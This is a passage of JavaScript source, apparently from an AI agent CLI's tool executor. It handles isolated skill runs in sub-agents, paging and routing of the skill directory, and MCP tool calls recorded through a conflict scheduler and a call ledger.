        match.executionIdentity?.contentDigest ||
        `sha256:${createHash("sha256").update(admittedSkillBody).digest("hex")}`;
      const toolSetDigest = `sha256:${createHash("sha256")
        .update(
          JSON.stringify(
            [...(effectiveAllowedToolNames || [])].map(String).sort(),
          ),
        )
        .digest("hex")}`;
      const policyDigest = `sha256:${createHash("sha256")
        .update(
          JSON.stringify({
            hasApprovalGate: Boolean(approvalGate),
            hasPermissionRules: Boolean(permissionRules),
            hasSandbox: Boolean(sandbox),
            hermeticExecution: hermeticExecution === true,
          }),
        )
        .digest("hex")}`;
      const invocationEnvironmentDigest =
        runtimeEligibility?.binding?.environmentDigest ||
        `sha256:${createHash("sha256")
          .update("chainlesschain.cli-skill-invocation-environment/v1\0")
          .update(
            JSON.stringify({
              node: process.versions.node,
              platform: process.platform,
              arch: process.arch,
              provider: llmOptions?.provider ?? null,
              model: llmOptions?.model ?? null,
              toolSetDigest,
              policyDigest,
            }),
          )
          .digest("hex")}`;
      const invocationStartedAt = Date.now();
      const invocationStart = startSkillInvocation({
        attributionRequired: ["automatic-candidate", "canary"].includes(
          skillLifecycleMode,
        ),
        evolutionRunId: workflowEffectId || sessionId,
        traceId: hookTraceId || sessionId,
        trajectorySegmentId: turnId || toolCallId,
        selectedSkillDigest,
        routerCandidates: [
          {
            digest: selectedSkillDigest,
            score: 1,
            reason: "explicit-run_skill",
          },
        ],
        providerModelVersion:
          llmOptions?.provider && llmOptions?.model
            ? `${llmOptions.provider}:${llmOptions.model}`
            : null,
        toolSetDigest,
        osSandboxPermissionPolicyDigest: policyDigest,
        taskCohort: "cli:run_skill",
        environmentDigest: invocationEnvironmentDigest,
      });
      const settleInvocation = (executionStatus, result = {}) =>
        settleSkillInvocation(invocationStart, {
          executionStatus,
          graderReceipts: result.graderReceipts || [],
          userCorrectionRef: result.userCorrectionRef || null,
          tokensInput:
            result.usage?.inputTokens || result.usage?.tokensInput || 0,
          tokensOutput:
            result.usage?.outputTokens || result.usage?.tokensOutput || 0,
          costUsd: result.usage?.costUsd || result.costUsd || 0,
          latencyMs: Date.now() - invocationStartedAt,
        });

      // Check if skill requests isolation (via SKILL.md frontmatter)
      const skillIsolation = match.isolation === true;
      if (skillIsolation) {
        const isolatedSkillTools = [
          "read_file",
          "search_files",
          "list_dir",
        ].filter(
          (toolName) =>
            !Array.isArray(effectiveAllowedToolNames) ||
            effectiveAllowedToolNames.includes(toolName),
        );
        // 用量归因: an isolated skill runs as a child loop whose real token
        // usage would otherwise be invisible — forward it into the parent
        // run's sink tagged origin:"skill" so `cc session usage --by skill`
        // can break it out. A nested frame passes through unchanged.
        const skillUsageSink = Array.isArray(subAgentUsageSink)
          ? subAgentUsageSink
          : null;
        if (strictUsageTelemetry === true) {
          _assertStrictUsageObserver(onUsageBoundary, "boundary");
          _assertStrictUsageObserver(onUsageSettlement, "settlement");
        }
        let skillSubRef = null;
        const projectSkillUsage = (event) =>
          event && event.attribution
            ? event
            : {
                ...event,
                ...(["model", "semantic-compaction"].includes(event?.source)
                  ? { workflowRequestSource: event.source }
                  : {}),
                source:
                  event?.source === "semantic-compaction"
                    ? "semantic-compaction"
                    : "subagent",
                attribution: {
                  origin: "skill",
                  skill: args.skill_name,
                  subagentId: skillSubRef?.id || null,
                  parentSessionId: sessionId || null,
                  depth: (subAgentDepth || 0) + 1,
                },
              };
        const observeSkillBoundary =
          strictUsageTelemetry === true
            ? (event) =>
                _notifyStrictUsageBoundary(
                  onUsageBoundary,
                  projectSkillUsage(event),
                )
            : null;
        const observeSkillSettlement =
          strictUsageTelemetry === true
            ? (event) =>
                _notifyStrictUsageSettlement(
                  onUsageSettlement,
                  projectSkillUsage(event),
                )
            : null;
        const observeSkillReceipt =
          strictUsageTelemetry === true &&
          typeof onProviderReceipt === "function"
            ? (event) =>
                _notifyStrictProviderReceipt(
                  onProviderReceipt,
                  projectSkillUsage(event),
                )
            : null;
        const projectSkillTool = (event) => ({
          ...event,
          attribution: event?.attribution || projectSkillUsage({}).attribution,
        });
        const observeSkillToolBoundary =
          strictUsageTelemetry === true
            ? (event) =>
                _notifyStrictToolObserver(
                  onToolCallBoundary,
                  projectSkillTool(event),
                  "boundary",
                )
            : null;
        const observeSkillToolSettlement =
          strictUsageTelemetry === true
            ? (event) =>
                _notifyStrictToolObserver(
                  onToolCallSettlement,
                  projectSkillTool(event),
                  "settlement",
                )
            : null;
        const skillLlmOptions = { ...(llmOptions || {}) };
        if (typeof llmOptions?.onStreamRetry === "function") {
          skillLlmOptions.onStreamRetry = (attempt, error, telemetry = {}) =>
            _notifyStrictRetryObserver(llmOptions.onStreamRetry, [
              attempt,
              error,
              projectSkillUsage(telemetry),
            ]);
        }
        // Run skill through isolated sub-agent context
        let subCtx;
        try {
          skillExecutionLease?.assertActive?.();
          runtimeEligibility = assertRuntime();
          subCtx = SubAgentContext.create({
            role: `skill-${args.skill_name}`,
            task:
              `Execute the "${args.skill_name}" skill using only the approved tools.\n\n` +
              `Authoritative skill instructions:\n${admittedSkillBody}\n\n` +
              `User input:\n${String(args.input || "").substring(0, 8000)}`,
            allowedTools: isolatedSkillTools,
            hookParentTraceId: hookTraceId || null,
            signal: skillExecutionSignal,
            toolAdmission,
            cwd,
            llmOptions: skillLlmOptions,
            ...(strictUsageTelemetry === true && workflowChildEffectId
              ? { workflowEffectId: workflowChildEffectId }
              : {}),
            ...(sessionBudget ? { sessionBudget } : {}),
            ...(hostResourceBudget ? { hostResourceBudget } : {}),
            ...(permissionRules ? { permissionRules } : {}),
            ...(permissionRulesProvider ? { permissionRulesProvider } : {}),
            ...(hostManagedToolPolicy
              ? {
                  hostManagedToolPolicy: {
                    ...hostManagedToolPolicy,
                    toolDefinitions: [],
                  },
                }
              : {}),
            ...(hostManagedToolPolicyAuthority
              ? {
                  hostManagedToolPolicyAuthority:
                    hostToolPolicyAuthorityForChild(
                      hostManagedToolPolicyAuthority,
                    ),
                }
              : {}),
            ...(planManager ? { planManager } : {}),
            ...(sandbox ? { sandbox } : {}),
            ...(Array.isArray(additionalDirectories)
              ? { additionalDirectories: [...additionalDirectories] }
              : {}),
            ...(approvalGate ? { approvalGate } : {}),
            ...(shellPolicyOverrides ? { shellPolicyOverrides } : {}),
            ...(classifyAllShell ? { classifyAllShell: true } : {}),
            ...(unattendedActionPolicy ? { unattendedActionPolicy } : {}),
            ...(mcpCallLedger ? { mcpCallLedger } : {}),
            ...(mcpConflictScheduler ? { mcpConflictScheduler } : {}),
            onUsage: skillUsageSink
              ? (u) => {
                  const forwarded = projectSkillUsage(u);
                  try {
                    skillUsageSink.push(forwarded);
                  } catch (error) {
                    if (strictUsageTelemetry === true) {
                      throw _runtimeUsageBoundaryFailure(
                        error,
                        "CC_USAGE_FORWARDING_FAILED",
                        "Isolated skill usage forwarding failed",
                      );
                    }
                  }
                }
              : null,
            ...(strictUsageTelemetry === true
              ? {
                  strictUsageTelemetry: true,
                  onUsageBoundary: observeSkillBoundary,
                  onUsageSettlement: observeSkillSettlement,
                  ...(observeSkillReceipt
                    ? { onProviderReceipt: observeSkillReceipt }
                    : {}),
                  onToolCallBoundary: observeSkillToolBoundary,
                  onToolCallSettlement: observeSkillToolSettlement,
                }
              : {}),
          });
        } catch (error) {
          skillExecutionLease?.release?.();
          throw error;
        }
        skillSubRef = subCtx;
        try {
          runtimeEligibility = assertRuntime();
          const result = await raceWithAbort(
            subCtx.run(args.input),
            skillExecutionSignal,
            "run_skill interrupted while the isolated child was running",
          );
          runtimeEligibility = assertRuntime();
          skillExecutionLease?.assertActive?.();
          throwIfAborted(
            skillExecutionSignal,
            "run_skill interrupted before child handoff",
          );
          const resolvedFailure =
            subCtx.status === "failed" ||
            result?.success === false ||
            Boolean(result?.error);
          if (resolvedFailure) {
            const failureDetail =
              result?.error?.message ||
              result?.error ||
              result?.summary ||
              `child status ${subCtx.status || "failed"}`;
            return attachDescriptor({
              success: false,
              isolated: true,
              skill: args.skill_name,
              invocationReceipt: settleInvocation("failed", result),
              code: result?.code || "CC_SKILL_ISOLATED_EXECUTION_FAILED",
              error: `Isolated skill execution failed: ${failureDetail}`,
              ...(result?.summary ? { summary: result.summary } : {}),
            });
          }
          return attachDescriptor({
            success: true,
            isolated: true,
            skill: args.skill_name,
            runtimeEligibility,
            invocationReceipt: settleInvocation("completed", result),
            summary: result.summary,
            toolsUsed: result.toolsUsed,
          });
        } catch (err) {
          if (
            isEvolutionIngressFailure(err) ||
            isFormalBudgetError(err) ||
            err?.runtimeLedgerPersistence === true ||
            err?.workflowEffectOutcomeUnknown === true
          ) {
            throw err;
          }
          if (
            signal?.aborted ||
            skillExecutionSignal?.aborted ||
            isAbortError(err)
          ) {
            throw err;
          }
          return attachDescriptor({
            success: false,
            isolated: true,
            skill: args.skill_name,
            invocationReceipt: settleInvocation("failed"),
            code: err?.code || "CC_SKILL_ISOLATED_EXECUTION_FAILED",
            error: `Isolated skill execution failed: ${err.message}`,
          });
        } finally {
          skillExecutionLease?.release?.();
        }
      }

      // Defense in depth: materializeSkill currently rejects this path before
      // reaching here. Keep the runtime fence explicit so a custom/legacy
      // loader can never re-enable arbitrary handler.js imports in the CLI
      // process or hand a Skill the raw MCP client/process broker.
      skillExecutionLease?.release?.();
      return attachDescriptor({
        error: `Skill "${args.skill_name}" cannot execute handler.js directly. Add isolation: true and use the controlled agent-tool path.`,
        code: "CC_SKILL_DIRECT_HANDLER_BLOCKED",
        invocationReceipt: settleInvocation("blocked"),
        policy: { decision: "blocked", via: "skill-execution-boundary" },
      });
    }

    case "list_skills": {
      const limit = args.limit ?? 20;
      const offset = args.offset ?? 0;
      if (
        !Number.isSafeInteger(limit) ||
        limit < 1 ||
        limit > 64 ||
        !Number.isSafeInteger(offset) ||
        offset < 0 ||
        offset > 10_000
      ) {
        return attachDescriptor({
          error:
            "Skill directory limit must be 1–64 and offset must be 0–10000.",
          code: "CC_SKILL_DIRECTORY_PAGE_INVALID",
        });
      }
      let skills = await filterSkillsByCwd(
        skillLoader.getResolvedSkills().filter(skillAllowed),
        cwd,
      );
      if (skills.length === 0) {
        return attachDescriptor({
          error: _skillAllowlist
            ? "No skills are available to this sub-agent (restricted by its contract's skill allow-list)."
            : "No skills found.",
        });
      }
      if (args.category) {
        skills = skills.filter(
          (s) => s.category.toLowerCase() === args.category.toLowerCase(),
        );
      }
      let routing = null;
      let outcomeAuthority = null;
      let vector = null;
      if (args.query) {
        outcomeAuthority = resolveSkillOutcomeAuthority(
          skillOutcomeIndex === undefined ? {} : { index: skillOutcomeIndex },
        );
        const vectorAuthority =
          skillVectorAuthority == null
            ? null
            : captureSkillVectorAuthority(skillVectorAuthority);
        vector =
          vectorAuthority === null
            ? null
            : await vectorAuthority.score({ query: args.query, skills });
        routing = routeSkillDescriptors({
          skills,
          query: args.query,
          target: { os: process.platform },
          vectorScores: vector?.scores ?? null,
          outcomeMetrics: outcomeAuthority.metrics,
          revocationReader: skillRetrievalRevocationReader ?? null,
          topK: Math.min(64, Math.max(1, skills.length)),
        });
        const byDigest = new Map(
          skills.map((skill) => [
            skill.executionIdentity?.contentDigest,
            skill,
          ]),
        );
        skills = routing.candidates
          .map(({ digest }) => byDigest.get(digest))
          .filter(Boolean);
        const decisionRuntime =
          skillDecisionRuntime == null
            ? null
            : captureSkillDecisionRuntime(skillDecisionRuntime);
        if (decisionRuntime !== null && routing.candidates.length > 0) {
          const decisionInputsFor = (result, descriptors) => {
            const descriptorsByDigest = new Map(
              descriptors.map((skill) => [
                skill.executionIdentity?.contentDigest,
                skill,
              ]),
            );
            return result.candidates.slice(0, 5).map((candidate) => {
              const descriptor = descriptorsByDigest.get(candidate.digest);
              return {
                candidate: {
                  id: candidate.id,
                  displayName: candidate.displayName,
                  description: descriptor?.description || candidate.displayName,
                  category: candidate.category,
                  digest: candidate.digest,
                  tags: Array.isArray(descriptor?.tags)
                    ? [...descriptor.tags]
                    : [],
                },
                // Scope and compatibility are local routing inputs. They never
                // leave the process, but changes invalidate the old advice.
                identity: {
                  namespace: candidate.namespace,
                  version: candidate.version,
                  paths: descriptor?.paths ?? null,
                  os: descriptor?.os ?? null,
                  capabilities: descriptor?.capabilities ?? null,
                },
              };
            });
          };
          const decisionInputs = decisionInputsFor(routing, skills);
          const snapshotFor = (result, inputs) =>
            JSON.stringify({
              candidates: inputs,
              selectedDigest: result.selected?.digest ?? null,
              conflicts: result.conflicts,
            });
          const decisionSnapshot = snapshotFor(routing, decisionInputs);
          const contextRevision = `routing-${createHash("sha256")
            .update(
              JSON.stringify({
                query: args.query,
                category: args.category ?? null,
                cwd,
                turnId: turnId || toolCallId || "list-skills",
                toolCallId: toolCallId ?? null,
                decisionSnapshot,
              }),
            )
            .digest("hex")}`;
          const decision = await decisionRuntime.suggest({
            query: args.query,
            candidates: decisionInputs.map(({ candidate }) => candidate),
            turnId: turnId || toolCallId || "list-skills",
            contextRevision,
            signal,
          });
          signal?.throwIfAborted();
          // The provider result belongs to the captured candidate set. Recheck
          // the persisted revocations and live loader before exposing advice.
          await skillRetrievalRevocationReader?.refresh();
          signal?.throwIfAborted();
          const refreshedSkills =
            typeof skillLoader.refreshResolvedSkills === "function"
              ? await skillLoader.refreshResolvedSkills()
              : skillLoader.getResolvedSkills();
          signal?.throwIfAborted();
          let currentSkills = await filterSkillsByCwd(
            refreshedSkills.filter(skillAllowed),
            cwd,
          );
          if (args.category) {
            currentSkills = currentSkills.filter(
              (s) => s.category.toLowerCase() === args.category.toLowerCase(),
            );
          }
          // The vector index can change while the decision provider is in
          // flight. Score the refreshed corpus again before comparing routing.
          vector =
            vectorAuthority === null
              ? null
              : await vectorAuthority.score({
                  query: args.query,
                  skills: currentSkills,
                });
          signal?.throwIfAborted();
          const currentRouting = routeSkillDescriptors({
            skills: currentSkills,
            query: args.query,
            target: { os: process.platform },
            vectorScores: vector?.scores ?? null,
            outcomeMetrics: outcomeAuthority.metrics,
            revocationReader: skillRetrievalRevocationReader ?? null,
            topK: Math.min(64, Math.max(1, currentSkills.length)),
          });
          const currentByDigest = new Map(
            currentSkills.map((skill) => [
              skill.executionIdentity?.contentDigest,
              skill,
            ]),
          );
          const currentDecisionSnapshot = snapshotFor(
            currentRouting,
            decisionInputsFor(currentRouting, currentSkills),
          );
          routing = currentRouting;
          skills = routing.candidates
            .map(({ digest }) => currentByDigest.get(digest))
            .filter(Boolean);
          signal?.throwIfAborted();
          if (
            decision.visible &&
            currentDecisionSnapshot === decisionSnapshot
          ) {
            routing = Object.freeze({
              ...routing,
              decisionSuggestion: Object.freeze({
                schema: decision.schema,
                decisionId: decision.decisionId,
                status: decision.status,
                reasonCode: decision.reasonCode,
                selectedDigest: decision.selectedDigest,
                selectedSkillId: decision.selectedSkillId,
                needsSkillProbability: decision.needsSkillProbability,
                choiceConfidence: decision.choiceConfidence,
                receiptRef: decision.receiptRef,
              }),
            });
          }
        }
      }
      if (!routing) {
        const key = (skill) =>
          `${skill.id}\u0000${skill.source || ""}\u0000${skill.executionIdentity?.contentDigest || ""}`;
        skills = [...skills].sort((left, right) =>
          key(left) < key(right) ? -1 : key(left) > key(right) ? 1 : 0,
        );
      }
      const totalCount = routing?.matchedCount ?? skills.length;
      const candidateCount = skills.length;
      skills = skills.slice(offset, offset + limit);
      const nextOffset =
        offset + skills.length < candidateCount ? offset + skills.length : null;
      const hasMore = offset + skills.length < totalCount;
      skillLoader.recordDescriptorUse?.(skills, {
        sessionId,
        turnId,
        loadedBecause: "list_skills",
      });
      return attachDescriptor({
        count: skills.length,
        totalCount,
        offset,
        limit,
        hasMore,
        nextOffset,
        ...(hasMore
          ? {
              hint:
                nextOffset == null
                  ? "Refine query or category to search beyond the top 64 matches."
                  : "Use nextOffset for the next page, or query/category to narrow the directory.",
            }
          : {}),
        ...(routing
          ? {
              routing: {
                schema: routing.schema,
                selectedDigest: routing.selected?.digest || null,
                conflicts: routing.conflicts,
                rejectedCount: routing.rejected.length,
                vectorAvailable: routing.vectorAvailable,
                vectorAuthority:
                  vector?.evidence ?? unavailableSkillVectorEvidence(),
                outcomeAuthority: outcomeAuthority.evidence,
                ...(routing.decisionSuggestion
                  ? { decisionSuggestion: routing.decisionSuggestion }
                  : {}),
              },
            }
          : {}),
        skills: skills.map((s) => ({
          id: s.id,
          category: s.category,
          source: s.source,
          hasHandler: s.hasHandler,
          description: (s.description || "").substring(0, 80),
          ...(routing
            ? (() => {
                const candidate = routing.candidates.find(
                  ({ digest }) => digest === s.executionIdentity?.contentDigest,
                );
                return candidate
                  ? {
                      digest: candidate.digest,
                      version: candidate.version,
                      contextCostTokens: candidate.contextCostTokens,
                      routeScore: candidate.score,
                      routeReason: candidate.reason,
                    }
                  : {};
              })()
            : {}),
        })),
      });
    }

    default:
      if (localToolExecutor?.kind === "mcp-resource") {
        if (!mcpClient) {
          return attachDescriptor({
            error: `MCP client is unavailable for tool: ${name}`,
          });
        }
        try {
          if (localToolExecutor.op === "list-templates") {
            const resourceTemplates =
              typeof mcpClient.listResourceTemplates === "function"
                ? mcpClient.listResourceTemplates(args?.server || undefined)
                : [];
            return attachDescriptor({
              count: resourceTemplates.length,
              resourceTemplates,
            });
          }
          if (localToolExecutor.op === "list") {
            const resources =
              typeof mcpClient.listResources === "function"
                ? mcpClient.listResources(args?.server || undefined)
                : [];
            return attachDescriptor({ count: resources.length, resources });
          }
          // op === "read"
          const uri = args?.uri;
          if (!uri || typeof uri !== "string") {
            return attachDescriptor({
              error: "read_mcp_resource requires a string 'uri' argument.",
            });
          }
          let server = args?.server;
          if (!server && typeof mcpClient.listResources === "function") {
            const match = mcpClient
              .listResources()
              .find((r) => r && r.uri === uri);
            server = match?.server;
          }
          if (!server) {
            return attachDescriptor({
              error: `Could not resolve which MCP server owns resource "${uri}". Pass 'server' explicitly.`,
            });
          }
          const result = signal
            ? await mcpClient.readResource(server, uri, { signal })
            : await mcpClient.readResource(server, uri);
          return attachDescriptor(
            result && typeof result === "object" ? result : { result },
          );
        } catch (err) {
          return attachDescriptor({
            error: `MCP resource access failed: ${safeMcpErrorMessage(err)}`,
          });
        }
      }

      // Internal tool-search tool (MCP context scaling): resolves deferred
      // MCP tool schemas from the registry attached at setup time. Read-only,
      // local — same risk class as list_skills, so no approval gate.
      if (localToolExecutor?.kind === "tool-search") {
        try {
          assertMcpCatalogBinding(mcpCatalogBinding, name);
        } catch (error) {
          return attachDescriptor({ error: error.message, code: error.code });
        }
        return attachDescriptor(
          executeToolSearch(localToolExecutor.registry, args || {}, {
            allowedToolNames: effectiveAllowedToolNames,
          }),
        );
      }

      if (localToolExecutor?.kind === "team-message") {
        if (
          localToolExecutor.inheritable !== false ||
          typeof localToolExecutor.execute !== "function"
        ) {
          return attachDescriptor({
            error:
              "Team message tool blocked because its host authority is invalid",
            code: "TEAM_MESSAGE_TOOL_AUTHORITY_INVALID",
            policy: {
              decision: "blocked",
              via: "team-message-authority",
            },
          });
        }
        try {
          const result = await localToolExecutor.execute(args || {}, {
            signal,
          });
          return attachDescriptor(
            result && typeof result === "object" ? result : { result },
          );
        } catch (error) {
          return attachDescriptor({
            error: `Team message tool failed: ${String(error?.message || error).slice(0, 2048)}`,
            code: String(
              error?.code || "TEAM_MESSAGE_TOOL_EXECUTION_FAILED",
            ).slice(0, 128),
            retryable:
              error?.code === "TEAM_MESSAGE_BRIDGE_TIMEOUT" ||
              Number.isSafeInteger(error?.retryAfterMs),
            ...(Number.isSafeInteger(error?.retryAfterMs)
              ? { retryAfterMs: error.retryAfterMs }
              : {}),
          });
        }
      }

      if (localToolExecutor?.kind === "mcp") {
        try {
          assertMcpCatalogBinding(mcpCatalogBinding, name);
        } catch (error) {
          return attachDescriptor({ error: error.message, code: error.code });
        }
        if (!mcpClient || typeof mcpClient.callTool !== "function") {
          return attachDescriptor({
            error: `MCP client is unavailable for tool: ${name}`,
          });
        }

        // Deferred-schema gate: a direct call to a tool whose schema was never
        // loaded returns a self-healing error embedding the schema (and marks
        // it loaded), instead of forwarding likely-malformed arguments to the
        // server. No-op unless tool search deferred this tool.
        const deferredGate = gateDeferredMcpCall(name, localToolExecutor);
        if (deferredGate) {
          return attachDescriptor(deferredGate);
        }

        // executeTool admitted this immutable snapshot before permission and
        // Hook processing; reuse the exact object for ledger and transport.
        const mcpWireInput = args;

        if (
          mcpDispatchAdmission !== null &&
          typeof mcpDispatchAdmission !== "function"
        ) {
          return attachDescriptor({
            error:
              "MCP tool blocked because the host dispatch authority is invalid",
            policy: {
              decision: "blocked",
              via: "mcp-dispatch-admission",
              code: "CC_MCP_DISPATCH_ADMISSION_INVALID",
            },
          });
        }

        const schedulerScopes = mcpLedgerScopes(mcpWireInput);
        const catalogDispatchAdmission = mcpCatalogBinding
          ? (metadata, dispatch) => {
              assertMcpCatalogBinding(mcpCatalogBinding, name);
              const admittedDispatch = () => {
                assertMcpCatalogBinding(mcpCatalogBinding, name);
                return dispatch();
              };
              return mcpDispatchAdmission
                ? mcpDispatchAdmission(metadata, admittedDispatch)
                : admittedDispatch();
            }
          : mcpDispatchAdmission;
        const ledgerEffectContract = mcpLedgerEffectContract(
          localToolDescriptor,
          hostToolPolicy,
        );
        const schedulerEffectContract = ledgerEffectContract.trusted
          ? createHostOwnedMcpEffectContract(ledgerEffectContract)
          : ledgerEffectContract;
        const scheduler =
          mcpConflictScheduler || directMcpConflictScheduler(mcpClient);
        let schedulerLease;
        try {
          schedulerLease = await scheduler.acquire(
            {
              effectContract: schedulerEffectContract,
              ...schedulerScopes,
            },
            { signal },
          );
        } catch (err) {
          return attachDescriptor({
            error: `MCP tool blocked by the effect conflict scheduler: ${err.message}`,
            policy: {
              decision: "blocked",
              via: "mcp-conflict-scheduler",
              code: err?.code || null,
            },
          });
        }

        try {
          const ledger = mcpCallLedger || createMcpCallLedger();
          let ledgerTicket;
          try {
            ledgerTicket = await ledger.begin({
              sessionId,
              turnId,
              ...(workflowEffectId
                ? {
                    workflowEffectId,
                    workflowChildEffectId,
                    workflowChildSequence,
                    workflowEffectProtocol,
                  }
                : {}),
              toolName: localToolExecutor.toolName,
              serverName: localToolExecutor.serverName,
              input: mcpWireInput,
              effectContract: ledgerEffectContract,
              ...schedulerScopes,
            });
          } catch (err) {
            return attachDescriptor({
              error: `MCP tool blocked because its call ledger prewrite failed: ${err.message}`,
              policy: {
                decision: "blocked",
                via: "mcp-ledger-prewrite",
                code: err?.code || null,
                ledgerId: err?.ledgerId || null,
                effect: err?.effect || null,
                blockMode: err?.blockMode || null,
              },
            });
          }

          const transportFailure = async (callError, phase = "call") => {
            const definitiveRpcFailure = isMcpRpcError(callError);
            const definitelyNotDispatched =
              safeMcpProperty(callError, "dispatched") === false;
            if (
              mcpTransportOutcomeIsUnsafe(ledgerEffectContract) &&
              !definitiveRpcFailure &&
              !definitelyNotDispatched
            ) {
              const resultAdmissionFailure =
                isMcpToolResultAdmissionError(callError);
              return attachDescriptor(
                mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                  phase,
                  reasonCode: resultAdmissionFailure
                    ? safeMcpErrorCode(
                        callError,
                        MCP_PROTOCOL_RESULT_INVALID_CODE,
                      )
                    : MCP_TRANSPORT_OUTCOME_UNKNOWN_CODE,
                }),
              );
            }
            const projectedError = projectMcpCallError(callError);
            try {
              await ledgerTicket.settle({
                status: "failed",
                error: projectedError,
              });
            } catch (ledgerError) {
              return attachDescriptor(
                mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                  phase: "settled",
                  reasonCode: safeMcpErrorCode(
                    ledgerError,
                    "CC_MCP_LEDGER_SETTLE_FAILED",
                  ),
                }),
              );
            }
            return attachDescriptor({
              error: `MCP tool execution failed: ${projectedError.message}`,
              mcpLedgerId: safeMcpProperty(ledgerTicket, "ledgerId") || null,
            });
          };

          let pendingResult;
          try {
            assertMcpCatalogBinding(mcpCatalogBinding, name);
            const callArguments = [
              localToolExecutor.serverName,
              localToolExecutor.toolName,
              mcpWireInput,
            ];
            if (signal || catalogDispatchAdmission || workflowEffectId) {
              callArguments.push({
                ...(signal ? { signal } : {}),
                ...(catalogDispatchAdmission
                  ? { dispatchAdmission: catalogDispatchAdmission }
                  : {}),
                ...(workflowEffectId
                  ? {
                      workflowEffectId,
                      workflowChildEffectId,
                      workflowChildSequence,
                      workflowEffectProtocol,
                    }
                  : {}),
              });
            }
            pendingResult = Reflect.apply(
              mcpClient.callTool,
              mcpClient,
              callArguments,
            );
          } catch (callError) {
            return await transportFailure(
              callError,
              isMcpToolResultAdmissionError(callError) ? "result" : "call",
            );
          }

          let result;
          if (
            pendingResult !== null &&
            (typeof pendingResult === "object" ||
              typeof pendingResult === "function")
          ) {
            if (isProxy(pendingResult)) {
              return attachDescriptor(
                mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                  phase: "result",
                  reasonCode: MCP_PROTOCOL_RESULT_INVALID_CODE,
                }),
              );
            }

            let nativePromise;
            try {
              nativePromise = pendingResult instanceof Promise;
            } catch (inspectionError) {
              return attachDescriptor(
                mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                  phase: "result",
                  reasonCode: safeMcpErrorCode(
                    invalidMcpProtocolResult(inspectionError),
                    MCP_PROTOCOL_RESULT_INVALID_CODE,
                  ),
                }),
              );
            }

            if (nativePromise) {
              try {
                result = await pendingResult;
              } catch (callError) {
                return await transportFailure(
                  callError,
                  isMcpToolResultAdmissionError(callError) ? "result" : "call",
                );
              }
            } else {
              let then;
              try {
                then = Reflect.get(pendingResult, "then", pendingResult);
              } catch (inspectionError) {
                return attachDescriptor(
                  mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                    phase: "result",
                    reasonCode: safeMcpErrorCode(
                      invalidMcpProtocolResult(inspectionError),
                      MCP_PROTOCOL_RESULT_INVALID_CODE,
                    ),
                  }),
                );
              }
              if (typeof then === "function") {
                try {
                  result = await new Promise((resolve, reject) => {
                    try {
                      Reflect.apply(then, pendingResult, [resolve, reject]);
                    } catch (thenError) {
                      reject(thenError);
                    }
                  });
                } catch (thenError) {
                  return attachDescriptor(
                    mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                      phase: "result",
                      reasonCode: safeMcpErrorCode(
                        invalidMcpProtocolResult(thenError),
                        MCP_PROTOCOL_RESULT_INVALID_CODE,
                      ),
                    }),
                  );
                }
              } else {
                result = pendingResult;
              }
            }
          } else {
            result = pendingResult;
          }

          try {
            result = admitMcpToolResult(
              localToolExecutor.serverName,
              result,
              localToolExecutor.toolResultConfig,
            ).result;
          } catch (resultError) {
            return await transportFailure(resultError, "result");
          }

          let protocolError;
          try {
            if (
              result !== null &&
              (typeof result === "object" || typeof result === "function") &&
              isProxy(result)
            ) {
              throw invalidMcpProtocolResult();
            }
            protocolError = result?.isError === true;
          } catch (inspectionError) {
            return attachDescriptor(
              mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                phase: "result",
                reasonCode: safeMcpErrorCode(
                  invalidMcpProtocolResult(inspectionError),
                  MCP_PROTOCOL_RESULT_INVALID_CODE,
                ),
              }),
            );
          }

          let settledLedgerRecord;
          try {
            settledLedgerRecord = await ledgerTicket.settle(
              protocolError
                ? {
                    status: "failed",
                    output: result,
                    error: new Error("MCP server returned isError=true"),
                  }
                : { status: "completed", output: result },
            );
          } catch (ledgerError) {
            return attachDescriptor(
              mcpOutcomeUnknownPayload(ledger, ledgerTicket, {
                phase: "settled",
                reasonCode: safeMcpErrorCode(
                  ledgerError,
                  "CC_MCP_LEDGER_SETTLE_FAILED",
                ),
              }),
            );
          }

          const mcpLedgerId = safeMcpProperty(ledgerTicket, "ledgerId") || null;
          const mcpLedgerPrewritePersisted =
            safeMcpProperty(ledgerTicket, "prewritePersisted") === true;
          const mcpLedgerSettlementPersisted =
            safeMcpProperty(settledLedgerRecord, "settlementPersistence") ===
            "persisted";
          try {
            if (result && typeof result === "object") {
              return attachDescriptor({
                ...result,
                mcpLedgerId,
                mcpLedgerPrewritePersisted,
                mcpLedgerSettlementPersisted,
              });
            }
            return attachDescriptor({
              result,
              mcpLedgerId,
              mcpLedgerPrewritePersisted,
              mcpLedgerSettlementPersisted,
            });
          } catch (projectionError) {
            return attachDescriptor({
              error:
                "MCP tool completed, but its result could not be projected safely; do not retry automatically.",
              code: MCP_RESULT_PROJECTION_FAILED_CODE,
              retryable: false,
              mcpLedgerId,
              mcpLedgerIncident: {
                phase: "result",
                code: safeMcpErrorCode(
                  projectionError,
                  MCP_RESULT_PROJECTION_FAILED_CODE,
                ),
              },
            });
          }
        } finally {
          schedulerLease.release();
        }
      }

      if (
        hostToolDefinition &&
        interaction &&
        typeof interaction.requestHostTool === "function"
      ) {
        const hostedResult = workflowEffectId
          ? await interaction.requestHostTool(
              name,
              args,
              Object.freeze({
                workflowEffectId,
                workflowChildEffectId,
                workflowChildSequence,
                workflowEffectProtocol,
              }),
            )
          : await interaction.requestHostTool(name, args);
        if (hostedResult?.success === false) {
          return attachDescriptor({
            error:
              hostedResult.error || `Hosted tool execution failed: ${name}`,
            policy: hostToolPolicy || null,
          });
        }

        if (hostedResult?.result && typeof hostedResult.result === "object") {
          return hostedResult.result;
        }

        return attachDescriptor({
          result:
            hostedResult &&
            Object.prototype.hasOwnProperty.call(hostedResult, "result")
              ? hostedResult.result
              : hostedResult,
        });
      }

      return attachDescriptor({ error: `Unknown tool: ${name}` });
  }
}

// ─── run_code implementation ──────────────────────────────────────────────

/**
 * Classify an error from code execution into a structured type with hints.
 * @param {string} stderr - stderr output
 * @param {string} message - error message
 * @param {number|null} exitCode - process exit code
 * @param {string} lang - language (python, node, bash)
 * @returns {{ errorType: string, hint: string }}
 */
export function classifyError(stderr, message, exitCode, lang) {
  const text = stderr || message || "";

  // Import / module errors
  if (/ModuleNotFoundError|ImportError|No module named/i.test(text)) {
